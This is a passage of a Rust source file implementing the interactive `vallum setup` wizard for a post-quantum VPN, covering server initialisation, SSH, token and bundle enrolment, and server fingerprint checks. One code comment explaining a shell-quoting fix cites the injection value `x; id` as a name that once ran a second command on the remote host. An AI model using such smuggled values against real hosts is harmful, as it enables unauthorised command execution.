// SPDX-License-Identifier: Apache-2.0

//! `vallum setup`: one entry point, two roles.
//!
//! A server and a client are the same daemon with different configs, which is
//! the right architecture and the wrong first impression: twenty subcommands
//! and a TOML file before anything works. This asks the one question that
//! decides everything — *what is this machine?* — and then runs exactly the
//! commands that role needs, printing the handoff to the other side.
//!
//! Interactive when a person is at the terminal, plain guidance when not, and
//! never a prompt that a script cannot answer.

use std::io::{BufRead, IsTerminal, Write};
use std::path::PathBuf;

use clap::Args;
use std::path::Path;

use ipnet::IpNet;
use vallum_crypto_sdk::SdkSuite;

use crate::commands::import::ImportArgs;
use crate::commands::server::InitArgs;
use crate::{say, Error};

#[derive(Debug, Args)]
pub struct SetupArgs {
    /// This machine accepts clients.
    #[arg(long, conflicts_with = "client")]
    pub server: bool,

    /// This machine connects to a server, from a `.vallum-bundle` file.
    #[arg(long, value_name = "BUNDLE", conflicts_with = "server")]
    pub client: Option<PathBuf>,

    /// Take the defaults and the host changes without asking.
    #[arg(long)]
    pub yes: bool,

    /// The address clients dial. Detected when absent.
    #[arg(long, value_name = "HOST:PORT")]
    pub endpoint: Option<String>,

    /// The tunnel address and prefix.
    #[arg(long, value_name = "CIDR")]
    pub address: Option<String>,

    /// The UDP address to listen on.
    #[arg(long, value_name = "ADDR:PORT", default_value = "0.0.0.0:51820")]
    pub listen: String,

    /// The instance name: the config file stem and the unit instance.
    ///
    /// Defaults to `vallum0` on a server, and to this machine's hostname on a
    /// client enrolled over SSH.
    #[arg(long, value_name = "NAME")]
    pub name: Option<String>,

    /// Enrol this machine from a client config the server wrote.
    ///
    /// The client side of `vallum peer add --client-config-out`: the server
    /// writes a config that names the key file it expects beside it, and this
    /// command is what the device runs once it has both. It finds the key,
    /// places the pair where the unit reads them, installs the service and
    /// proves the tunnel.
    ///
    /// The key never leaves this device, which is the whole point of the file
    /// path - so the device must already have it, and this command says so if
    /// it does not.
    #[arg(long, value_name = "FILE", conflicts_with_all = ["server", "client", "remote"])]
    pub client_config: Option<PathBuf>,

    /// Do not install the systemd units; place the files and say how to run it.
    ///
    /// The same switch `vallum server init` has. It is what makes the
    /// receiver usable where there is no systemd - a container, a namespace, or
    /// a machine whose units are managed by something else.
    #[arg(long)]
    pub no_service: bool,

    /// Accept a bundle that carries this client's **private key**.
    ///
    /// A bundle is the one enrolment path where the key existed on another
    /// machine first. Every other path generates it here, so the safe
    /// alternative always exists - which is why a bundle carrying the key is
    /// refused by default rather than warned about.
    #[arg(long)]
    pub allow_shipped_key: bool,

    /// Enrol this machine against a server over SSH, which needs no bundle and
    /// never sends this machine's private key anywhere.
    #[arg(long, value_name = "USER@HOST", conflicts_with_all = ["server", "client", "join", "token"])]
    pub remote: Option<String>,

    /// The server config to edit when enrolling with `--remote` (for a server
    /// whose instance is not `vallum0`).
    #[arg(long, value_name = "FILE", requires = "remote")]
    pub remote_config: Option<PathBuf>,

    /// Enrol with a single-use token, for machines that cannot SSH to the
    /// server. Takes the `vallum1-join:…` ticket `vallum peer invite` prints,
    /// or a bare `host:port` together with --invite-id and --token.
    ///
    /// `-` reads the ticket from stdin, which keeps the token it carries out
    /// of `ps` and out of the shell's history.
    #[arg(long, value_name = "TICKET|HOST:PORT|-", conflicts_with_all = ["server", "client", "remote"])]
    pub join: Option<String>,

    /// Enrol with a key this device already generated (`vallum keygen`),
    /// instead of generating a fresh one at join time. Required to redeem a
    /// **pinned** invite (`peer invite --public-key`, ADR-0047): the
    /// responder accepts only the key the invite was bound to. The private
    /// half never leaves this machine; it is copied beside the new config.
    #[arg(long, value_name = "FILE", requires = "join")]
    pub key: Option<PathBuf>,

    /// The suite a freshly generated join key is minted under: id (decimal or
    /// `0x` hex) or name (`x25519-sntrup761`, `x25519-mlkem768`, `tri-hybrid`,
    /// `post-lattice`, `post-lattice-dual`). Must match the server's key suite —
    /// a peer line from a different suite is a config error on the daemon.
    /// Defaults to `post-lattice-dual`; use `post-lattice` for a 0x0004 server
    /// or `tri-hybrid` for a legacy 0x0003 server. Ignored when `--key`
    /// supplies an existing key (the key's own suite governs).
    #[arg(long, default_value = "post-lattice-dual", value_name = "ID")]
    pub suite: String,

    /// Set from the global `--allow-insecure-key-permissions` flag by the
    /// dispatcher; not a flag of its own. Governs the `--key` file's mode
    /// check, exactly as `pubkey` and `run` govern theirs.
    #[arg(skip)]
    pub allow_insecure_key_permissions: bool,

    /// The single-use token from `vallum peer invite`, or `-` to read it from
    /// stdin so it stays out of shell history and `ps`.
    #[arg(long, value_name = "TOKEN", requires = "join")]
    pub token: Option<String>,

    /// The invite id from `vallum peer invite` (32 hex characters).
    #[arg(long, value_name = "HEX", requires = "join")]
    pub invite_id: Option<String>,

    /// HTTPS/HTTP API fronting URL for `--join` (e.g. `https://cdn.example.com/_vallum/enroll`)
    /// when UDP enrolment is blocked.
    #[arg(long, value_name = "URL", requires = "join")]
    pub front_url: Option<String>,

    /// Optional HTTP `Host:` header override when enrolling through `--front-url`
    /// (for CDN domain fronting).
    #[arg(long, value_name = "HOST", requires = "front_url")]
    pub front_host: Option<String>,

    /// Refuse unless the server's fingerprint matches this. Printed by
    /// `vallum peer invite`; it is how a client knows it reached the right
    /// server rather than one that answered first.
    ///
    /// It works on the file path too, and there it matters most: a config
    /// copied over email, USB or a chat can be anything, and the fingerprint
    /// is the one thing the operator can check against the server itself.
    #[arg(long, value_name = "FINGERPRINT", requires = "join")]
    pub expect: Option<String>,

    /// The fingerprint to check on the file path. The same value as `--expect`,
    /// but a separate flag, because `--expect` requires `--join` and the file
    /// path has no ticket.
    #[arg(long, value_name = "FINGERPRINT", requires = "client_config")]
    pub expect_server: Option<String>,

    /// On a server, allow devices to enrol with a one-time token (opens UDP
    /// `listen + 1`).
    #[arg(long)]
    pub enroll: bool,

    /// Print every step and change nothing.
    #[arg(long)]
    pub dry_run: bool,

    /// Set by the `vallum join` subcommand's mapping, never by a flag: the
    /// stdin advice in the argv-exposure warning names the command shape the
    /// operator actually typed (`vallum join -` vs `vallum setup --join -`).
    #[arg(skip)]
    pub via_join_command: bool,
}

/// The address plan `vallum setup --server` offers. It must be the same plan
/// `vallum server init` uses (`server::DEFAULT_ADDRESSES`), or the documented
/// install path produces a /24 - 253 addresses - while the documentation
/// claims the /20's 4,094.
const DEFAULT_ADDRESS: &str = "10.7.0.1/20";

/// `vallum setup`.
///
/// # Errors
///
/// Whatever the command it dispatches to fails with.
pub fn setup(args: &SetupArgs) -> Result<(), Error> {
    if args.server {
        return as_server(args);
    }
    if let Some(bundle) = &args.client {
        return as_client(bundle, args.dry_run, false, args.allow_shipped_key);
    }
    if let Some(remote) = &args.remote {
        return as_remote(remote, args);
    }
    if let Some(config) = &args.client_config {
        return as_client_config(config, args);
    }
    if let Some(join) = &args.join {
        let ticket = read_ticket_arg(
            join,
            std::io::stdin().lock(),
            stdin_advice(args.via_join_command),
        )?;
        return as_join(&ticket, args);
    }
    if !std::io::stdin().is_terminal() {
        return guidance();
    }
    match ask_role()? {
        Role::Server => as_server(args),
        Role::Client => as_interactive_client(args),
    }
}

/// What the machine is for. The only question that changes everything after it.
enum Role {
    Server,
    Client,
}

fn as_interactive_client(args: &SetupArgs) -> Result<(), Error> {
    say!();
    say!("How will this client enrol with the server?");
    say!("  1) Over SSH — generates the key here; nothing secret leaves (recommended)");
    say!("  2) With a one-time invite token (`vallum peer invite` on the server)");
    say!("  3) From a .vallum-bundle file (offline / air-gapped)");
    say!();
    loop {
        match prompt("Choose 1, 2, or 3", Some("1"))?.as_str() {
            "1" | "ssh" | "remote" => {
                let remote = prompt("The server's SSH target (e.g. you@vpn.example.com)", None)?;
                if remote.is_empty() {
                    return Err(Error::Usage(
                        "give an SSH target like you@vpn.example.com".to_owned(),
                    ));
                }
                return as_remote(&remote, args);
            }
            "2" | "token" | "join" => {
                let ticket = prompt(
                    "Paste the join ticket (`vallum1-join:…` from `vallum peer invite`)",
                    None,
                )?;
                let joined = SetupArgs {
                    client_config: None,
                    allow_shipped_key: false,
                    no_service: false,
                    expect_server: None,
                    server: false,
                    client: None,
                    remote: None,
                    remote_config: None,
                    join: Some(ticket.clone()),
                    key: args.key.clone(),
                    suite: args.suite.clone(),
                    allow_insecure_key_permissions: args.allow_insecure_key_permissions,
                    token: None,
                    invite_id: None,
                    front_url: None,
                    front_host: None,
                    expect: None,
                    enroll: false,
                    endpoint: None,
                    address: None,
                    listen: args.listen.clone(),
                    name: args.name.clone(),
                    yes: args.yes,
                    dry_run: args.dry_run,
                    via_join_command: args.via_join_command,
                };
                return as_join(&ticket, &joined);
            }
            "3" | "bundle" => {
                let bundle = ask_bundle()?;
                return as_client(&bundle, args.dry_run, true, args.allow_shipped_key);
            }
            other => say!("`{other}` is not one of the three. Type 1, 2, or 3."),
        }
    }
}

fn ask_role() -> Result<Role, Error> {
    say!("Vallum — a post-quantum tunnel between two machines.");
    say!();
    say!("What is this machine?");
    say!("  1) A server — other machines connect to it");
    say!("  2) A client — it connects to a server");
    say!();
    loop {
        match prompt("Choose 1 or 2", Some("1"))?.as_str() {
            "1" | "s" | "server" => return Ok(Role::Server),
            "2" | "c" | "client" => return Ok(Role::Client),
            other => say!("`{other}` is not one of the two. Type 1 or 2."),
        }
    }
}

/// Ask whether devices may enrol with a one-time token.
///
/// Asked, not assumed: it opens a second UDP port and runs another root
/// service, which is not something to switch on behind an operator's back.
fn ask_enroll(listen: &str) -> Result<bool, Error> {
    if !std::io::stdin().is_terminal() {
        return Ok(false);
    }
    let port = listen_port(listen).unwrap_or(51820).saturating_add(1);
    say!();
    say!("Devices can join in two ways: you hand them a bundle or SSH to them, or");
    say!("they use a one-time token you print with `vallum peer invite`.");
    say!("The token way needs UDP {port} open and a small responder service.");
    match prompt("Allow token enrolment? (y/N)", Some("n"))?.as_str() {
        "y" | "Y" | "yes" => Ok(true),
        _ => Ok(false),
    }
}

fn as_server(args: &SetupArgs) -> Result<(), Error> {
    let interactive = std::io::stdin().is_terminal() && !args.yes;
    let endpoint = match (&args.endpoint, interactive) {
        (Some(endpoint), _) => Some(endpoint.clone()),
        (None, true) => {
            // Shown, never defaulted: the detected address is usually private,
            // and accepting it silently is how a bundle ends up dialling
            // something only the LAN can reach.
            if let Some(detected) =
                crate::commands::server::detected_endpoint(listen_port(&args.listen)?)
            {
                say!("  this machine's address is {detected} — private if clients are off-LAN");
            }
            loop {
                let answer = prompt("The address clients dial (a public name or IP)", None)?;
                if answer.is_empty() {
                    break None;
                }
                if plausible_endpoint(&answer) {
                    break Some(answer);
                }
                // `1`, or a line that was meant for another prompt, is not a
                // host — and an endpoint is copied into every bundle, so a
                // wrong one is discovered by a client that cannot connect.
                say!("`{answer}` is not an address. Give a name or an IP, like vpn.example.com.");
            }
        }
        (None, false) => None,
    };
    let address = match (&args.address, interactive) {
        (Some(address), _) => address.clone(),
        (None, true) => {
            // A wizard that hands an unvalidated value to `init` and lets the
            // error surface four steps later has not prevented anything.
            loop {
                let answer = prompt("The tunnel address", Some(DEFAULT_ADDRESS))?;
                match answer.parse::<IpNet>() {
                    Ok(_) => break answer,
                    Err(_) => say!("`{answer}` needs a prefix, like {DEFAULT_ADDRESS}. Try again."),
                }
            }
        }
        (None, false) => DEFAULT_ADDRESS.to_owned(),
    };
    let network = address
        .parse::<IpNet>()
        .map(|prefix| prefix.trunc().to_string())
        .unwrap_or_else(|_| address.clone());

    let instance = args.name.clone().unwrap_or_else(|| "vallum0".to_owned());
    let init = InitArgs {
        config: crate::host::paths::config_dir().join(format!("{instance}.toml")),
        name: Some(instance.clone()),
        suite: args.suite.clone(),
        addresses: vec![address.clone()],
        listen: args.listen.clone(),
        endpoint,
        control: None,
        dns: Vec::new(),
        user: None,
        no_nat: false,
        no_firewall: false,
        no_forward: false,
        no_service: false,
        no_host: false,
        dry_run: args.dry_run,
        force: false,
        json: false,
        enroll: args.enroll || (!args.yes && ask_enroll(&args.listen)?),
        // The interactive walk keeps the personal default; service isolation
        // is an explicit choice (`--client-isolation` or the config key).
        client_isolation: false,
        account_tenancy: false,
    };

    if interactive && !args.dry_run {
        say!();
        say!("This will, on this machine:");
        say!("  · generate the server key in /etc/vallum/ (never overwritten)");
        say!("  · write {}", init.config.display());
        say!("  · enable IP forwarding and persist it");
        say!(
            "  · open UDP {} in the host firewall",
            listen_port(&args.listen)?
        );
        say!("  · add the NAT masquerade for {network}");
        say!("  · install and start the vallum@{instance} service");
        say!();
        if !confirm("Do that?", true)? {
            say!("Nothing was changed.");
            return Ok(());
        }
    }

    crate::commands::server::init(&init)?;
    if args.dry_run {
        return Ok(());
    }

    let add_client = if args.yes {
        false
    } else if interactive {
        confirm("Add your first client now?", true)?
    } else {
        false
    };
    if !add_client {
        say!();
        say!("Next: enrol a client — on that machine, run");
        say!("   sudo vallum setup --remote you@<this-host>");
        say!("or mint a one-time token here with `sudo vallum peer invite <name>`.");
        return Ok(());
    }

    let name = prompt("A name for that client", Some("laptop"))?;
    if init.enroll {
        crate::commands::peer::peer(&crate::commands::peer::PeerArgs {
            command: crate::commands::peer::PeerCommand::Invite(
                crate::commands::peer::InviteArgs {
                    name,
                    config: init.config.clone(),
                    public_key: None,
                    public_key_file: None,
                    psk: false,
                    shaping: None,
                    pools: Vec::new(),
                    ttl: 15,
                    seal_aad: None,
                    json: false,
                },
            ),
        })?;
        return Ok(());
    }
    let bundle = PathBuf::from(format!("{name}.vallum-bundle"));
    crate::commands::peer::add_for_setup(&init.config, &name, &bundle)?;

    say!();
    say!(
        "Next: get {} to the client, then run this there:",
        bundle.display()
    );
    say!("   scp {} <user>@<client>:", bundle.display());
    say!("   sudo vallum setup --client {}", bundle.display());
    Ok(())
}

/// The bundle to import: what the operator names, or the only one in sight.
fn ask_bundle() -> Result<PathBuf, Error> {
    // A prompt that asks for a file without saying what it is, where it came
    // from, or what happens next is a riddle, not a question.
    say!("A .vallum-bundle is the one file your server produced when it enrolled");
    say!("this machine. It holds the client's config, its private key, and the");
    say!("server's address — nothing else is needed from the server.");
    say!();
    let found: Vec<PathBuf> = std::fs::read_dir(".")
        .map(|entries| {
            entries
                .flatten()
                .map(|entry| entry.path())
                .filter(|path| {
                    path.extension()
                        .is_some_and(|extension| extension == "vallum-bundle")
                })
                .collect()
        })
        .unwrap_or_default();
    let default = match found.as_slice() {
        [only] => Some(only.display().to_string()),
        _ => None,
    };
    loop {
        let answer = prompt(
            "The .vallum-bundle file the server gave you",
            default.as_deref(),
        )?;
        if answer.is_empty() {
            return Err(Error::Usage(
                "give the path to a .vallum-bundle file, or ask the server for one: \
                 `vallum peer add <name> --ship-key --bundle-out <name>.vallum-bundle`"
                    .to_owned(),
            ));
        }
        let path = PathBuf::from(&answer);
        if path.is_file() {
            return Ok(path);
        }
        say!(
            "`{answer}` does not exist here. On the server it was written by \
             `vallum peer add`, and copied over with `scp`."
        );
        if default.is_some() && answer != default.clone().unwrap_or_default() {
            continue;
        }
        continue;
    }
}

/// What a bundle will actually do, read from the bundle itself.
struct Summary {
    name: String,
    endpoint: String,
    full_tunnel: bool,
    dns: bool,
}

fn summarise(bundle: &std::path::Path) -> Result<Summary, Error> {
    let text = std::fs::read_to_string(bundle).map_err(|source| Error::IoPath {
        action: "read the bundle",
        path: bundle.to_path_buf(),
        source,
    })?;
    let parsed: serde_json::Value = serde_json::from_str(&text)
        .map_err(|error| Error::Usage(format!("{} is not a bundle: {error}", bundle.display())))?;
    let config = parsed
        .get("config")
        .and_then(|config| config.as_str())
        .ok_or_else(|| Error::Usage(format!("{} has no config", bundle.display())))?;
    let line = |key: &str| {
        config
            .lines()
            .find(|line| line.trim_start().starts_with(key))
            .map(|line| line.trim().to_owned())
            .unwrap_or_default()
    };
    let allowed = line("allowed_ips");
    Ok(Summary {
        name: parsed
            .get("name")
            .and_then(|name| name.as_str())
            .unwrap_or("client")
            .to_owned(),
        endpoint: line("endpoint")
            .trim_start_matches("endpoint = ")
            .trim_matches('"')
            .to_owned(),
        full_tunnel: allowed.contains("0.0.0.0/0") || allowed.contains("::/0"),
        dns: config.contains("\ndns = ") || config.starts_with("dns = "),
    })
}

fn as_client(
    bundle: &std::path::Path,
    dry_run: bool,
    interactive: bool,
    allow_shipped_key: bool,
) -> Result<(), Error> {
    let summary = summarise(bundle)?;
    say!();
    say!("{} — {}", bundle.display(), summary.name);
    say!("   server     {}", summary.endpoint);
    say!(
        "   routing    {}",
        if summary.full_tunnel {
            "every destination through the tunnel (a full tunnel)"
        } else {
            "only the prefixes the server routes"
        }
    );
    if summary.dns {
        say!("   DNS        the server's resolver, while the tunnel is up");
    }
    say!();
    say!("Importing it will write the config and its key (0600), and install and");
    say!("start the vallum@{} service.", summary.name);
    if interactive && !confirm("Do that?", true)? {
        say!("Nothing was changed.");
        return Ok(());
    }
    if dry_run {
        say!(
            "would import {} and start the tunnel for it",
            bundle.display()
        );
        return Ok(());
    }
    let root = nix::unistd::Uid::effective().is_root();
    let import = ImportArgs {
        allow_shipped_key,
        bundle: bundle.to_path_buf(),
        output_dir: None,
        force: false,
        // Joining is the client's own act, not a file handed over by a
        // stranger; the report still prints, the refusal does not apply.
        strict: false,
        allow_hooks: false,
        install: root,
    };
    crate::commands::import::import(&import)?;
    say!();
    if root {
        // Installed: the only thing left is to confirm it works.
        say!("Check it with `vallum doctor`, then watch it with `vallum tui`.");
    } else {
        // Not installed: say the one thing `import` did not.
        say!("To run it as a service instead, re-run this with sudo.");
    }
    Ok(())
}

/// What a client config and its key look like on this device, once checked.
#[derive(Debug)]
struct ClientFiles {
    /// The instance name: the config file's stem.
    name: String,
    /// The config's text.
    text: String,
    /// Where the private key is.
    key: PathBuf,
    /// The server's public line, as the peer stanza names it.
    ///
    /// This is the trust anchor the operator carries, so it is the one thing
    /// that can be checked against the server itself.
    server_public_line: Option<String>,
}

/// Check a client config and its key without touching anything.
///
/// The validation is separated from the placement so it can be tested without
/// writing to /etc, and so the one thing that can go wrong - a missing key -
/// is reported before anything is moved.
fn resolve_client_files(path: &Path) -> Result<ClientFiles, Error> {
    let text = std::fs::read_to_string(path).map_err(|source| Error::IoPath {
        action: "read the client config",
        path: path.to_path_buf(),
        source,
    })?;
    let config = vallum_config::Config::load(path).map_err(|error| {
        Error::Usage(format!(
            "{} is not a config Vallum can use: {error}",
            path.display()
        ))
    })?;
    let name = path
        .file_stem()
        .map(|stem| stem.to_string_lossy().into_owned())
        .filter(|stem| !stem.is_empty())
        .unwrap_or_else(|| "vallum0".to_owned());

    // The config names its own key, and the key never leaves this device - so
    // the device is the only party that can have it. If it is not here, the
    // message is the remedy, because there is nothing else the user can do.
    let key = crate::config::resolve_key_path(path, &config.interface.private_key);
    if !key.is_file() {
        return Err(Error::Usage(format!(
            "the config names its private key `{}`, and there is no such file beside it.\n\
             The key never leaves this device, so it has to be made here:\n\
             \n     vallum keygen --output {}\n\
             \n then run this command again.",
            config.interface.private_key.display(),
            key.display(),
        )));
    }

    // The server's public line, from the peer stanza. Taken from the text
    // rather than re-encoded from the parsed key, because the line is what the
    // operator reads off the server and compares.
    let server_public_line = text.split_once("[[peer]]").and_then(|(_, peers)| {
        peers.lines().find_map(|line| {
            let rest = line.trim().strip_prefix("public_key = \"")?;
            rest.split('"').next().map(str::to_owned)
        })
    });

    Ok(ClientFiles {
        name,
        text,
        key,
        server_public_line,
    })
}

/// Enrol this machine from a client config the server wrote.
///
/// This is the receiver the file path never had. Before it, the client side
/// of `peer add --client-config-out` was prose: copy the TOML to
/// /etc/vallum, name the key file exactly as the peer is named, enable two
/// units by hand. Now it is one command.
/// Check a client config's server against a fingerprint the operator was
/// given separately.
///
/// A config that travelled over email, USB or a chat can be anything. The
/// fingerprint is the one thing that can be compared with the server itself,
/// and it is the only trust anchor on the file path that is not simply
/// "whatever this file says".
///
/// Separated from the receiver so the decision is testable without a
/// filesystem or a root.
fn check_server_fingerprint(expect: &str, server_line: Option<&str>) -> Result<String, Error> {
    let server_line = server_line.ok_or_else(|| {
        Error::Usage(
            "the config names no server public line, so there is nothing to check against the \
             fingerprint"
                .to_owned(),
        )
    })?;
    let got = crate::keys::fingerprint(server_line);
    if !got.eq_ignore_ascii_case(expect.trim()) {
        return Err(Error::Precondition(format!(
            "this is not the server you were given a config for.\n\
             \x20 expected {}\n\
             \x20 the config names {}\n\
             Nothing was written. If the server was rebuilt, ask for a new config; \
             if not, treat this as an attack.",
            expect.trim(),
            got
        )));
    }
    Ok(got)
}

fn as_client_config(path: &Path, args: &SetupArgs) -> Result<(), Error> {
    let files = resolve_client_files(path)?;
    let root = nix::unistd::Uid::effective().is_root();
    let name = files.name.clone();

    say!("enrolling `{name}` from {}", path.display());

    // Before anything is written: is this the server the operator meant? A
    // file copied over email, USB or a chat can be anything, and the
    // fingerprint is the one thing that can be checked against the server
    // itself - read it off the server's console, or read it out over a
    // channel you already trust.
    if let Some(expect) = &args.expect_server {
        let got = check_server_fingerprint(expect, files.server_public_line.as_deref())?;
        say!("   ok    server fingerprint {got}");
    }

    if root {
        let directory = crate::host::paths::config_dir().to_path_buf();
        std::fs::create_dir_all(&directory).map_err(|source| Error::IoPath {
            action: "create",
            path: directory.clone(),
            source,
        })?;
        let config_path = directory.join(format!("{name}.toml"));
        let key_path = directory.join(format!("{name}.key"));

        // The key is renamed to sit beside the config, and the config is told
        // the new name: the server named it after the PEER, and the file name
        // is this machine's business.
        let text = vallum_config::with_local_private_key(&files.text, &format!("{name}.key"));
        let text = vallum_config::with_local_fwmark(&text);
        crate::keys::write_private(&config_path, text.as_bytes())?;
        std::fs::copy(&files.key, &key_path).map_err(|source| Error::IoPath {
            action: "copy the private key",
            path: files.key.clone(),
            source,
        })?;
        // The units drop capabilities, so root loses CAP_DAC_OVERRIDE and
        // cannot read a 0600 file owned by anyone else.
        for path in [&config_path, &key_path] {
            let _ = std::os::unix::fs::chown(path, Some(0), Some(0));
        }
        say!("   config     {}", config_path.display());
        say!("   key        {}", key_path.display());
        if args.no_service {
            // The files are placed; the unit is not installed. Where there is
            // no systemd, or the units belong to something else, this is the
            // whole job.
            say!("   service    skipped (--no-service)");
            say!(
                "Run it with `sudo vallum run --config {}`.",
                config_path.display()
            );
            return Ok(());
        }
        crate::commands::server::install_service(&name, false)?;
        let server_address = vallum_config::Config::load(&config_path)
            .ok()
            .and_then(|config| config.peers.first().and_then(|peer| peer.endpoint.clone()));
        prove_tunnel(&name, &config_path, server_address.as_deref());
        say!(
            "Check it with `vallum status --config {}`, then watch it with `vallum tui`.",
            config_path.display()
        );
        return Ok(());
    }

    // Not root: the files stay where they are, and the user is told how to
    // run it - with the config path, not a guess.
    let text = vallum_config::with_local_private_key(&files.text, &format!("{name}.key"));
    let text = vallum_config::with_local_fwmark(&text);
    let config_path = path
        .parent()
        .unwrap_or(Path::new("."))
        .join(format!("{name}.toml"));
    crate::keys::write_private(&config_path, text.as_bytes())?;
    say!("   config     {}", config_path.display());
    say!("   key        {} (this machine only)", files.key.display());
    say!(
        "Run it with `sudo vallum run --config {}`,",
        config_path.display()
    );
    say!("or re-run this with sudo to install it as a service.");
    let _ = args;
    Ok(())
}

/// Name what actually went wrong when the SSH leg of an enrolment fails.
///
/// Three different causes arrive as one exit status, and the old message called
/// all of them "the server refused the enrolment" - which is wrong twice over:
/// the server refused nothing, and the causes need different remedies. A sudo
/// that wants a password, a `vallum` that is not installed, and an ssh
/// connection that failed are three different problems, and the user can only
/// fix the one they are actually having.
/// Quote a value for a POSIX shell.
///
/// ssh passes the remote command to the remote's shell, so a value that is
/// interpolated into that command is shell input. Single quotes make
/// everything inside literal; the only thing that cannot appear inside them
/// is a single quote, so one is closed, escaped and reopened.
fn shell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "'\\''"))
}

fn ssh_failure(code: Option<i32>, stderr: &str, remote: &str, name: &str) -> String {
    let text = stderr.to_ascii_lowercase();
    let (reason, remedy) = if code == Some(127) || text.contains("command not found") {
        (
            "the server has no `vallum` on that user's PATH",
            "install it there first (the same installer: sudo ./scripts/install.sh), then enrol again".to_owned(),
        )
    } else if text.contains("terminal is required")
        || text.contains("no tty")
        || text.contains("askpass")
        || text.contains("a password is required")
    {
        (
            "the server's sudo wants a password, and this command runs with no terminal to ask on",
            format!(
                "give that user passwordless sudo for `vallum peer enroll`, or enrol with a \
                 bundle instead: vallum peer add {name} --ship-key --bundle-out {name}.vallum-bundle"
            ),
        )
    } else if code == Some(255) {
        (
            "the ssh connection itself failed",
            format!("check the login first: ssh {remote} true"),
        )
    } else {
        (
            "the server refused the enrolment",
            "the server's own words are below".to_owned(),
        )
    };
    format!(
        "the enrolment of `{name}` over SSH did not work: {reason}.\n\
         {remedy}\n\
         \n   the server said: {stderr}"
    )
}

/// Enrol this machine against a server over SSH.
///
/// The key is generated here and stays here; only the public line travels, over
/// the SSH channel the operator already trusts. The server hands back its own
/// public line and the address it allocated — nothing secret either way.
fn as_remote(remote: &str, args: &SetupArgs) -> Result<(), Error> {
    let name = args
        .name
        .clone()
        .or_else(hostname)
        .unwrap_or_else(|| "client".to_owned());
    if args.dry_run {
        say!("would generate a key here and enrol `{name}` on {remote} over SSH");
        say!("   nothing secret would leave this machine");
        return Ok(());
    }

    // Already enrolled here? Then this run is about installing or starting it,
    // not about enrolling again: a second enrolment would present a new key and
    // the server would rightly refuse it.
    if let Some(existing) = existing_enrolment(&name, crate::host::paths::config_dir()) {
        say!("already enrolled: {}", existing.display());
        return start_existing(&existing, &name);
    }

    let seed = crate::entropy::seed();
    let mint_suite_id = crate::commands::keys::parse_suite(&args.suite)?;
    let secret = crate::keys::new_secret(mint_suite_id, false, seed);
    let suite = SdkSuite::from_id(secret.suite).map_err(|error| Error::Suite(error.to_string()))?;
    let identity = crate::keys::identity(&suite, &secret)?;
    let public_line = crate::keys::encode_public(secret.suite, &identity.to_peer());
    say!("generated a key here; the private half does not leave this machine");

    let config_flag = match &args.remote_config {
        Some(path) => format!(" --config {}", shell_quote(&path.display().to_string())),
        None => String::new(),
    };
    // ssh runs the remote command through the REMOTE'S SHELL, so every value
    // that goes into it is shell input, not an argument. An unquoted name -
    // which comes from `--name`, and can be anything - was an injection into
    // the host being enrolled: `x; id` ran a second command there, and the
    // config path was the same.
    let remote_command = format!(
        "sudo vallum peer enroll {}{config_flag} --public-key-file /dev/stdin --json",
        shell_quote(&name)
    );
    // `VALLUM_SSH_OPTS` is split on whitespace and passed as literal
    // arguments, never through a shell. `vallum-ops` sets it so the enrolment
    // it runs cannot prompt or hang; sudo/pkexec reset the caller's
    // environment, so a user cannot inject flags into the privileged run.
    // Without these, a direct `vallum setup --remote` — no vallum-ops in the
    // middle — runs ssh with no options at all, and a host that does not
    // resolve or a key that needs a passphrase hangs the enrolment on a
    // prompt nobody is watching. vallum-ops sets the variable itself, so the
    // defaults only fill the gap the environment leaves.
    let ssh_opts: Vec<String> = match std::env::var("VALLUM_SSH_OPTS") {
        Ok(opts) if !opts.trim().is_empty() => opts.split_whitespace().map(String::from).collect(),
        _ => ["-o", "BatchMode=yes", "-o", "ConnectTimeout=10"]
            .iter()
            .map(|flag| flag.to_string())
            .collect(),
    };
    let mut child = std::process::Command::new("ssh")
        .args(&ssh_opts)
        // `--` ends ssh's options: a remote that starts with a dash is a
        // hostname, not an option.
        .arg("--")
        .arg(remote)
        .arg(&remote_command)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .map_err(|source| Error::IoPath {
            action: "run ssh",
            path: PathBuf::from("ssh"),
            source,
        })?;
    if let Some(stdin) = child.stdin.as_mut() {
        use std::io::Write as _;
        stdin
            .write_all(public_line.as_bytes())
            .map_err(|error| Error::Usage(format!("could not send the public line: {error}")))?;
    }
    let output = child
        .wait_with_output()
        .map_err(|error| Error::Usage(format!("ssh: {error}")))?;
    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        return Err(Error::Precondition(ssh_failure(
            output.status.code(),
            stderr.trim(),
            remote,
            &name,
        )));
    }
    let report: serde_json::Value = serde_json::from_slice(&output.stdout)
        .map_err(|error| Error::Usage(format!("the server's answer was not JSON: {error}")))?;
    let config_text = report
        .get("config")
        .and_then(|config| config.as_str())
        .ok_or_else(|| Error::Usage("the server's answer had no config".to_owned()))?;
    let address = report
        .get("address")
        .and_then(|a| a.as_str())
        .unwrap_or("?");
    let endpoint = report
        .get("endpoint")
        .and_then(|e| e.as_str())
        .unwrap_or("?");

    let server_address = report
        .get("server_address")
        .and_then(|address| address.as_str());
    // The server tells us whether the peer was actually applied to the running
    // daemon. Ignoring that verdict is how a client ends up holding a config
    // that can never handshake: the enrolment "succeeds", the file is written,
    // and the failure surfaces 35 seconds later as "no handshake within 35s",
    // which points at the client rather than at the server.
    let applied = report.get("applied").and_then(|a| a.as_bool());
    if applied == Some(false) {
        return Err(Error::Precondition(
            "the server accepted the peer but did NOT apply it to the running daemon.\n\
             Its own report says: applied no. The most common cause is that the\n\
             server's vallum daemon is not running, or was started with --no-service.\n\
             On the server: sudo systemctl start vallum@<interface>\n\
             Then enrol the device again."
                .to_owned(),
        ));
    }
    // Before anything is written: is this the server the invite named?
    if let Some(expect) = &args.expect {
        let server_line = config_text
            .lines()
            .find_map(|line| line.trim().strip_prefix("public_key = \""))
            .and_then(|rest| rest.split('"').next())
            .ok_or_else(|| {
                Error::Usage("the answer had no server public line to check".to_owned())
            })?;
        let got = crate::keys::fingerprint(server_line);
        if !got.eq_ignore_ascii_case(expect.trim()) {
            return Err(Error::Precondition(format!(
                "this is not the server the invite named.\n\
                 \x20 expected {}\n\
                 \x20 answered {}\n\
                 Nothing was written. If the server was rebuilt, mint a new invite; \
                 if not, treat this as an attack.",
                expect.trim(),
                got
            )));
        }
        say!("   ok    server fingerprint {got}");
    }
    place_config(
        &name,
        config_text,
